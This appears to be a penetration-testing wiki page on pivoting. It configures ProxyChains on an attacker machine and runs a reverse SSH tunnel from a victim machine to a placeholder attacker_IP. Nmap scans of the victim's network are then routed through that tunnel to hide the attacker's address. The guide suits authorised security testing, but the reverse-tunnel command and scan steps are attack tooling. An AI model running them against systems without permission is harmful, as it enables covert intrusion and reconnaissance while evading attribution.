= Configuring ProxyChains for Enhanced Anonymity =

== Pre-requisites: ==
* '''Ensure <code>xclip</code> is installed for RDP functionality.'''

== On the Attacker Box: ==

=== 1. Edit ProxyChains Configuration ===
If you haven't already configured ProxyChains, open the configuration file with:
<source lang="bash">
sudo nano /etc/proxychains4.conf
</source>
; '''Modify ProxyChains Configuration:'''
* '''Comment out''' <code>strict_chain</code>
* '''Uncomment''' <code>dynamic_chain</code>
* '''Uncomment''' <code>quiet_mode</code>
* '''Comment''' <code>proxy_dns</code>

; '''Change the Default Config'''
Change from <code>socks4 127.0.0.1 9080</code> to <code>socks5 127.0.0.1 [YourPreferredPort]</code> where <code>[YourPreferredPort]</code> is the port number you choose.

=== 2. Verify SSH Service Status and Start if Necessary ===
* '''Check if SSH service is running:'''
<source lang="bash">
sudo systemctl status ssh.service
</source>
* '''If the SSH service is not started, start it with:'''
<source lang="bash">
sudo systemctl start ssh.service
</source>

=== 3. Configure Port Forwarding Rule on pfSense ===
This step is crucial for setting up a tunnel from the victim machine back to the attacker's machine.

=== 4. Establish SSH Tunnel from Victim Machine ===
On the victim's machine, run:
<source lang="bash">
ssh -N -f -R 127.0.0.1:9080 attacker_username@attacker_IP -p unique_pivot_port
</source>
'''Note:''' This command will not produce output. Verify the connection by checking open ports on the attacker machine.

=== 5. Use ProxyChains to Route Traffic through the SSH Tunnel ===
To perform an Nmap scan through the proxy, use:
<source lang="bash">
sudo proxychains nmap -iL scope -F -sT -Pn | tee fast_scan
</source>
This step ensures that the scanning traffic is routed through the established SSH tunnel, leveraging the port forwarding rule for anonymity.

== Additional Notes: ==
* '''Ensure to refer to the wiki for screenshots and more detailed steps if necessary.'''
* The process involves setting up an SSH tunnel from the victim machine to the attacker's machine, thereby allowing the attacker to route traffic (such as Nmap scans) through the tunnel, effectively masking their true IP address.
